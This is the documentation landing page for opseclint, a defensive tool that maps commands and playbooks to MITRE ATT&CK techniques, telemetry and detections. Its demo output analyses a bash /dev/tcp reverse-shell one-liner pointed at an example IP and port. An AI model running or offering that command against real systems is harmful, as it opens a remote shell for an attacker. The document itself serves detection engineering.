# opseclint

**opseclint** points at a command, a script, or a post-exploitation playbook and
statically resolves each action to the [MITRE ATT&CK](https://attack.mitre.org)
technique(s) it implements, the host telemetry it emits, and the detections that
would fire, each with a detectability score. It answers one question: **"what
would a defender see?"** across **Linux/auditd**, **Windows/Sysmon**, and
**macOS/Endpoint Security**.

![opseclint demo](demo.svg)

```console
$ opseclint -c 'bash -i >& /dev/tcp/198.51.100.10/4444 0>&1'

opseclint — detection-coverage report (linux-auditd)
1 line analyzed, 1 finding

  L1  [CRITICAL 82]  Bash /dev/tcp reverse shell — interactive C2 channel
        technique  T1059.004 Command and Scripting Interpreter: Unix Shell
        telemetry  bash execve() followed by connect() to attacker IP
        detection  Sigma: Reverse shell via /dev/tcp redirection (proc_creation_lnx)

summary  loudest action: CRITICAL (82)
```

## Who it's for

- **Detection engineers** validating coverage: "if an operator ran this, would
  my ruleset catch it, and with what telemetry?"
- **Purple teams** mapping an engagement's actions to expected detections.
- **Red teams** (under authorization) reasoning about a playbook's telemetry
  footprint.

!!! warning "Detectability, not evasion"
    opseclint describes the defensive signal an action generates. It does not
    recommend "quieter" alternatives. Absence of a finding means only that
    nothing in the knowledge base matched, and never that an action is
    stealthy.

## Where to go next

| I want to… | Read |
| ---------- | ---- |
| Install it | [Install](install.md) |
| Analyze a command or script | [Usage](usage.md) |
| Check what a sensor actually recorded | [Ingest real telemetry](telemetry.md) |
| Use a real SigmaHQ ruleset, test or explain one rule | [Sigma rules](sigma.md) |
| Put a ruleset under test | [Regression tests](regression.md) |
| Find blind spots in a playbook | [Coverage gaps and diffs](coverage.md) |
| Find rules a sensor config or SIEM index can never feed | [Detection feasibility](feasibility.md) |
| Get JSON, SARIF, Navigator layers, EDR mappings | [Output formats](outputs.md) |
| Gate a pipeline on it | [CI and GitHub](ci.md) |
| Understand the score | [Score and internals](scoring.md) |
| Call it from code or an AI agent | [Library and agents](library-and-agents.md) |

Release history is in the
[CHANGELOG](https://github.com/ezekiellabs/opseclint/blob/main/CHANGELOG.md),
and the known gaps are listed under
[Next in the README](https://github.com/ezekiellabs/opseclint#next).
